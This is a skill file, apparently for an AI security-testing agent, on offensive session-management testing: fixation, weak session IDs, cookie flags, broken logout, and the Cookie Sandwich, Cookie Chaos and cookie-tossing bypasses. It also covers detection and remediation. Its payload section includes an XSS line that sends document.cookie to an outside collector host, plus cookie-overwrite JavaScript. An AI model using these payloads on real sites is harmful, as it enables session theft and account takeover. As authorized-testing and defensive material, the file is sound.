---
name: godmode-session-attacks
description: "Session management attacks for authorized web/API testing: session fixation, weak/predictable session-ID entropy and analysis (Burp Sequencer), missing cookie flags (HttpOnly, Secure, SameSite) and the XSS/CSRF impact, session puzzling (variable overloading), broken logout and server-side invalidation, concurrent-session and session-not-rotated-on-privilege-change flaws, token-in-URL leakage, and session hijacking/replay. Covers cookie and token lifecycle mapping, entropy testing, and safe PoC. Overlaps JWT session tokens and CSRF. Load when testing cookies, session IDs, 'remember me' tokens, logout behavior, or any server-managed session state."
version: "1.2.0"
last_verified: "2026-12-25"
category: auth
surface: "Web / API session management"
severity: high
difficulty: intermediate
triggers:
  - "session fixation"
  - "session management"
  - "session hijacking"
  - "cookie flags"
  - "session id entropy"
  - "session puzzling"
  - "logout flaw"
  - "session replay"
  - "samesite cookie"
  - "remember me token"
tags:
  - session
  - cookies
  - authentication
  - auth
  - access-control
mitre:
  - T1539
  - T1550.004
cwe:
  - CWE-384
  - CWE-613
  - CWE-331
  - CWE-1004
owasp:
  - "A07:2021"
  - "A07:2025"
  - "WSTG-SESS-03"
  - "WSTG-SESS-02"
capec:
  - CAPEC-61
tools:
  - burp-suite
  - burp-sequencer
  - ffuf
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-jwt
  - godmode-auth-bypass
  - godmode-oauth
  - godmode-mfa-bypass
authorization: required
sources:
  - title: "OWASP — Session Management Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html"
    kind: standard
  - title: "OWASP WSTG — Session Management Testing"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/06-Session_Management_Testing/"
    kind: standard
  - title: "PortSwigger Web Security Academy — Authentication (session handling)"
    url: "https://portswigger.net/web-security/authentication"
    kind: docs
  - title: "OWASP — SameSite / Cross-Site Request Forgery Prevention Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html"
    kind: standard
  - title: "HackTricks — Cookies & session attacks"
    url: "https://book.hacktricks.xyz/pentesting-web/hacking-with-cookies"
    kind: research
  - title: "PortSwigger Research — Stealing HttpOnly cookies with the cookie sandwich technique"
    url: "https://portswigger.net/research/stealing-httponly-cookies-with-the-cookie-sandwich-technique"
    date: "2025"
    kind: research
  - title: "PortSwigger Research — Cookie Chaos: How to bypass __Host and __Secure cookie prefixes (Zakhar Fedotkin)"
    url: "https://portswigger.net/research/cookie-chaos-how-to-bypass-host-and-secure-cookie-prefixes"
    date: "2025"
    kind: research
  - title: "PortSwigger bambdas — CookiePrefixBypass custom action (author d0ge)"
    url: "https://github.com/PortSwigger/bambdas/blob/main/CustomAction/CookiePrefixBypass.bambda"
    kind: tool
  - title: "Snyk Labs — Hijacking OAuth flows via cookie tossing (GitPod CVE-2024-21583)"
    url: "https://labs.snyk.io/resources/hijacking-oauth-flows-via-cookie-tossing/"
    date: "2024-11-26"
    kind: research
  - title: "MDN — meta http-equiv: set-cookie is deprecated and ignored by browsers"
    url: "https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/meta/http-equiv"
    kind: docs
  - title: "MDN — Firefox 68 release notes (meta http-equiv set-cookie no longer supported, bug 1457503)"
    url: "https://developer.mozilla.org/en-US/docs/Mozilla/Firefox/Releases/68"
    date: "2019-07"
    kind: docs
  - title: "MDN — Set-Cookie: cookie prefixes (__Secure-, __Host-, __Host-Http-)"
    url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie"
    kind: docs
  - title: "NVD — CVE-2022-40958 (Firefox: secure-context cookie overwrite via special characters)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2022-40958"
    date: "2022-09"
    kind: cve
---

# Session Management Attacks — Offensive Testing Methodology

After login, a session ID (or token) is the only thing standing between a request and an account. The attacks here either steal/replay that identifier, make the victim use an identifier the attacker knows (fixation), guess it (weak entropy), or exploit the server never properly ending it (broken logout, no rotation on privilege change). Most are low-complexity and high-frequency in real engagements.

> **Authorization:** Only test session handling for accounts and apps within a written, authorized scope. Demonstrate hijacking/fixation between two test accounts you control — never ride a real user's session. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Capture the session mechanism.** Cookie name(s), JWT vs opaque ID, `Set-Cookie` flags, where the token travels (header/cookie/URL), and "remember me" tokens.
2. **Fixation:** does the pre-login session ID survive authentication unchanged?
3. **Entropy:** are IDs predictable? (Burp Sequencer / structural analysis.)
4. **Flags & scope:** `HttpOnly`, `Secure`, `SameSite`, `Domain`, `Path`, expiry.
5. **Lifecycle:** logout invalidation (server-side), rotation on privilege change, concurrent sessions, idle/absolute timeout.
6. **Prove hijack/fixation/replay** safely between two test accounts; report the flaw.

---

## Reconnaissance & Surface Mapping

```text
# Inspect every Set-Cookie:
Set-Cookie: SESSION=abc...; Path=/; HttpOnly; Secure; SameSite=Lax
# Record for each cookie: name, flags, Domain/Path scope, expiry (session vs persistent).
# Identify: is the session opaque (server-side state) or a JWT (-> godmode-jwt)?
# Find secondary tokens: remember_me, csrf, auth, refresh — and where tokens appear in URLs.
```

Collect 200+ session IDs (log in/out repeatedly or hit the token-issuing endpoint) for entropy analysis.

---

## Detection & Triage

```text
# TRIAGE 1 — session fixation
#   Note the session ID BEFORE login. Log in. Did the server issue a NEW ID?
#   Same ID survives auth -> fixation: an attacker who plants an ID in the victim's browser
#   (via URL param, subdomain cookie, or XSS) owns the post-login session.

# TRIAGE 2 — entropy
#   Feed captured IDs to Burp Sequencer; or eyeball structure (base64-encoded username? counter?
#   timestamp? short length?). Low entropy / structure -> prediction/brute.

# TRIAGE 3 — cookie flags
#   Missing HttpOnly -> XSS can steal the cookie. Missing Secure -> leaks over HTTP.
#   SameSite=None/absent -> CSRF surface (pair with CSRF tests).

# TRIAGE 4 — logout / lifecycle
#   Log out, then replay a request with the OLD cookie. Still works -> no server-side
#   invalidation. Also test: cookie valid after password change? after long idle?
```

Decision tree (highest-impact, lowest-noise first):

```text
pre-login ID survives auth AND is settable (T1)  -> fixation. Demonstrate with two browsers. STOP.
else old cookie works after logout (T4)           -> broken invalidation. Replay to confirm.
else missing HttpOnly + XSS present (T3)          -> steal cookie; or legacy parser -> Cookie Sandwich.
else __Host-/__Secure- relied on (T3)             -> Cookie Chaos / prefix bypass from a forbidden context.
else broad Domain + weak subdomain                -> cookie tossing overwrites parent-domain cookie.
else low entropy / structure (T2)                 -> Sequencer + decode -> predict/brute adjacent IDs.
else session key written by an unauth flow        -> session puzzling.
else no rotation on privilege change / concurrency-> widened fixation window / invisible hijack.
```

---

## Exploitation

### 1. Session fixation

```text
# Preconditions: server accepts an attacker-chosen session ID and keeps it across login.
# Delivery of the fixed ID to the victim:
#   - URL/param: https://app/?sessionid=KNOWN  (if app reads session from URL)
#   - Subdomain cookie injection: set Domain=.target.com from a sibling/XSS'd subdomain
#   - CRLF / response splitting that injects a Set-Cookie header (godmode-crlf-injection)
#   - Historical only: <meta http-equiv="Set-Cookie"> via HTML injection. Firefox dropped it in 68
#     (bug 1457503) and MDN documents that browsers now ignore the pragma; do not report it as a vector.
# Then: victim logs in using KNOWN id -> attacker reuses KNOWN id -> authenticated as victim.
```

Confirm the two conditions (settable + survives auth) before claiming impact.

### 2. Weak session-ID prediction / brute

```text
# Structural weakness examples:
#   base64("user:1001:1706...") -> decode, change user id, re-encode
#   sequential or timestamp-seeded IDs -> predict neighbors
# Burp Sequencer: 'Live capture' 1000s of tokens -> FIPS/entropy estimate.
# If predictable, brute adjacent/likely IDs against an authenticated endpoint.
```

### 3. Missing cookie flags -> steal/leak

```text
# No HttpOnly: document.cookie theft via XSS -> exfil to collaborator (pair with XSS skill).
# No Secure: cookie sent over cleartext HTTP (MITM/HSTS-less) -> capture on the wire.
# SameSite=None/absent + no CSRF token: cross-site requests ride the session (-> CSRF).
# Overly-broad Domain=.target.com: a vulnerable subdomain can read/set the main cookie.
```

### 4. Session puzzling (variable overloading)

```text
# The app stores different things in the same session variable at different stages
# (e.g. the password-reset flow writes session["user"] without authentication, and a
#  later authenticated page trusts session["user"]). Walk a partial flow to populate a
# session variable the app later treats as "logged in". Map which flows write which keys.
```

### 5. Broken logout / no invalidation

```text
# After logout, replay a captured authenticated request with the old cookie/token.
#   Still 200 with data -> logout only cleared the client cookie, not server state.
# JWT sessions: "logout" that doesn't blacklist the token means a stolen token is valid
#   until exp (-> godmode-jwt). Refresh tokens not revoked on logout = persistence.
```

### 6. No rotation on privilege change / concurrent sessions

```text
# Session not rotated after login or after a privilege elevation (e.g. step-up to admin)
#   -> fixation window widens and old IDs retain new privileges.
# Concurrent sessions: log in from two contexts; if both stay valid with no limit/notice,
#   a hijacked session is invisible to the user.
# Remember-me tokens: long-lived, sometimes derived from predictable data or not revoked.
```

### 7. Token-in-URL leakage

Session IDs/tokens in URLs leak via `Referer`, browser history, proxy logs, and shared links. Find any endpoint that puts the token in the query string.

---

## Payload Arsenal

The curated techniques above cover the common path; the **full arsenal** — session recon checklist, fixation delivery vectors, entropy/prediction patterns, cookie-flag abuse, the **Cookie Sandwich** HttpOnly-steal payload, the **Cookie Chaos** `__Host-`/`__Secure-` prefix bypass, session puzzling, broken-logout replay, rotation/concurrency/remember-me checks, and token-in-URL leakage — is in [`arsenal.md`](arsenal.md).

```text
# fixation deliver:  https://app/?PHPSESSID=KNOWN   |  Set-Cookie: SESSION=KNOWN; Domain=.target.com
# HttpOnly steal via XSS:  <script>fetch('https://oast/?c='+document.cookie)</script>
# Cookie Sandwich (HttpOnly, legacy parser):  Cookie: p1="start; sessionId=secret; p2=end"
# Cookie tossing:  document.cookie="SESSION=atk; Domain=.target.com; Path=/auth/callback"   (from a subdomain)
# Cookie Chaos:    document.cookie=`${String.fromCodePoint(0x2000)}__Host-SESSION=atk; Domain=.target.com; Path=/`
# broken logout:  replay the OLD cookie on an authed request AFTER logout -> still 200?
# puzzling:  walk a partial reset/registration flow that writes session["user"], then hit a page that trusts it
```

## Bypass Playbook

These are mostly logic/config/parser flaws. High-signal moves (full set, each tied to the control it defeats, in [`bypasses.md`](bypasses.md)):

- **Cookie Sandwich:** defeat `HttpOnly` via legacy RFC2109 parsing + a reflecting endpoint and read channel (`$Version=1` enabler; control cookie order).
- **Cookie Chaos:** the browser sees `\u2000__Host-x` (not prefixed) and lets a subdomain set it; a backend that strips Unicode whitespace from names (Django `str.strip()`) reads `__Host-x`, and last-wins replaces the real cookie. Java stacks honouring `$Version=1` may also re-split a cookie into a forged `__Host-` one. Probe with PortSwigger's CookiePrefixBypass bambda.
- **Cookie tossing:** from a subdomain you control, set your cookie with `Domain=<parent>` and a more specific `Path`; browsers send longer-path cookies first, so the app reads yours on that path only (fixation, CSRF-token overwrite, OAuth account-link hijack). A `__Host-` cookie cannot be tossed this way.
- **SameSite:** `Lax` still sends on top-level GET navigations; sibling subdomains are same-site.
- **Fixation precondition:** app reads ID from URL though it ignores the cookie; keeps server state keyed on the old ID after regeneration.
- **Logout/revocation:** client-only logout, JWT without denylist, un-revoked refresh/remember-me.

---

## Current Techniques & Recent CVEs

Verify any CVE/version against the vendor advisory before reporting.

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| 2025 | **Cookie Sandwich** — abuse legacy RFC2109 parsing to make a reflecting endpoint echo an `HttpOnly` cookie | apps on legacy cookie parsers (e.g. Tomcat `$Version`) + a reflection/read channel | PortSwigger Research; defeats HttpOnly |
| 2025 | **Cookie Chaos** (Zakhar Fedotkin) — forge `__Host-`/`__Secure-` cookies from a subdomain via leading Unicode whitespace that the server trims, or legacy `$Version=1` splitting on Java servers | apps relying on cookie prefixes behind trimming/legacy parsers | PortSwigger Research; CookiePrefixBypass bambda; earlier: CVE-2022-40958 (Firefox < 105) |
| 2024-11 | **Cookie tossing -> OAuth/session hijack** (#10, PortSwigger top 10 of 2024) — tossed session cookie with a callback-specific `Path` makes the victim's OAuth link land on the attacker's account | multi-subdomain apps / OAuth clients with user-controlled or XSS-able subdomains | Snyk Labs (Elliot Ward, 2024-11-26); GitPod CVE-2024-21583, fixed with `__Host-` |
| ongoing | **Fixation where ID survives auth** | apps not rotating the session on login | OWASP Session Mgmt Cheat Sheet |
| ongoing | **JWT "logout" without revocation** | stateless JWT sessions | token valid until exp; needs denylist (-> godmode-jwt) |
| ongoing | **SameSite default drift** — browsers defaulting Lax, apps relying on it | cross-site POST CSRF where devs assumed protection | OWASP CSRF Prevention Cheat Sheet |
| ongoing | **Subdomain cookie scoping** (`Domain=.target.com`) abused from a weak subdomain | multi-subdomain apps | cookie tossing / fixation |
| ongoing | **Low-entropy / structured session IDs** in bespoke frameworks | custom session generators | Burp Sequencer analysis |

Framework/appliance session CVEs (predictable IDs, fixation, non-invalidation) recur — check the specific product's advisory and version.

---

## Proving Impact (Safe PoC)

- **Fixation:** with two test accounts/browsers you control, plant a known ID in "victim" browser, log that account in, and show the "attacker" browser reusing the ID to reach the account — one read-only action, screenshotted.
- **Broken logout:** show the same request succeeding before and after logout with the captured cookie (your own account).
- **Entropy:** present the Sequencer report / decoded structure rather than brute-forcing real users.
- Never hijack a real user's live session; use your own accounts and redact session values in the report.

## Detection / Defender View

- **In logs:** a single session ID used from multiple IPs/user-agents concurrently (hijack/fixation); authenticated requests succeeding after a logout event for that session; session IDs appearing in URLs/Referer; many token-issuance requests from one source (entropy harvesting); cookies set with `Domain` broader than the issuing host.
- **Signatures/queries:** alert on reuse of a pre-auth session ID post-auth (no rotation); flag sessions valid after logout/password-change events; detect `Set-Cookie` missing `HttpOnly`/`Secure`/`SameSite` in responses; monitor concurrent-session counts per account.
- **Hunt:** accounts active from improbable dual locations; long-lived remember-me tokens still valid after credential changes; session variables populated by unauthenticated flows.

## Remediation

- **Rotate the session ID on every privilege change** (login, step-up) and never accept client-supplied session IDs — kills fixation (OWASP).
- **Strong, random session IDs** (≥128 bits from a CSPRNG), opaque, no embedded data.
- **Set cookie flags:** `HttpOnly`, `Secure`, `SameSite=Lax`/`Strict`, narrowest `Domain`/`Path`, and sensible expiry; never put session tokens in URLs.
- **Real logout:** invalidate server-side state on logout; for JWTs, use short TTLs plus a revocation/denylist and revoke refresh tokens.
- **Timeouts:** idle and absolute session expiry; cap/annotate concurrent sessions and notify users of new logins.
- **Scope cookies tightly** so a compromised subdomain can't touch the main session; pair with CSRF tokens regardless of SameSite.
- **Use `__Host-` session and CSRF cookies** (no `Domain`, `Path=/`) to stop tossing, and make the server reject, not trim, cookie names with leading whitespace or non-token characters; disable legacy RFC 2109 `$Version` handling in the cookie parser.
- Follow the OWASP Session Management Cheat Sheet.

## Engagement Cheatsheet

```text
# 1. capture cookie(s)+flags; opaque vs JWT; find tokens in URLs
# 2. fixation: pre-login ID survives login? settable by attacker?
# 3. entropy: Burp Sequencer on 1000s of IDs; decode structure
# 4. flags: HttpOnly/Secure/SameSite/Domain scope
# 5. logout: replay old cookie post-logout; JWT revocation; refresh-token revoke
# 6. rotation on privilege change; concurrent sessions; remember-me lifetime
# 7. prove fixation/replay with two test accounts; report flaw + flags
```

## Pitfalls & OPSEC

- A session ID that *changes* at login defeats fixation — confirm it survives before reporting.
- Burp Sequencer needs a large, consistently-captured sample; mixing token types skews entropy results.
- "Logout works" in the UI (cookie gone client-side) is not server-side invalidation — always replay the old token.
- SameSite behavior depends on the browser's default and the request type — test actual cross-site requests, don't assume.
- Opaque session hijack PoCs can disturb the real user's session; use isolated test accounts.

## Key References

- CWE-384 (fixation), CWE-613 (insufficient expiration), CWE-331 (insufficient entropy), CWE-1004 (missing HttpOnly); OWASP A07:2021/A07:2025, WSTG-SESS-03 (fixation), WSTG-SESS-02 (cookie attributes); CAPEC-61; ATT&CK T1539, T1550.004.
- OWASP Session Management Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html
- OWASP WSTG — Session Management Testing — https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger — Authentication / session handling — https://portswigger.net/web-security/authentication
- OWASP CSRF Prevention (SameSite) Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html
- PortSwigger Research — Cookie sandwich (steal HttpOnly) — https://portswigger.net/research/stealing-httponly-cookies-with-the-cookie-sandwich-technique
- PortSwigger Research — Cookie Chaos (Fedotkin; __Host-/__Secure- bypass) — https://portswigger.net/research/cookie-chaos-how-to-bypass-host-and-secure-cookie-prefixes
- PortSwigger bambdas — CookiePrefixBypass — https://github.com/PortSwigger/bambdas/blob/main/CustomAction/CookiePrefixBypass.bambda
- Snyk Labs — OAuth hijack via cookie tossing (2024-11-26) — https://labs.snyk.io/resources/hijacking-oauth-flows-via-cookie-tossing/
- MDN — meta http-equiv (set-cookie ignored) — https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/meta/http-equiv
- MDN — Set-Cookie cookie prefixes — https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie
- NVD — CVE-2022-40958 — https://nvd.nist.gov/vuln/detail/CVE-2022-40958
- HackTricks — Hacking with cookies — https://book.hacktricks.xyz/pentesting-web/hacking-with-cookies
- Companion files: [`arsenal.md`](arsenal.md) (full attack set), [`bypasses.md`](bypasses.md) (session defense bypass playbook).
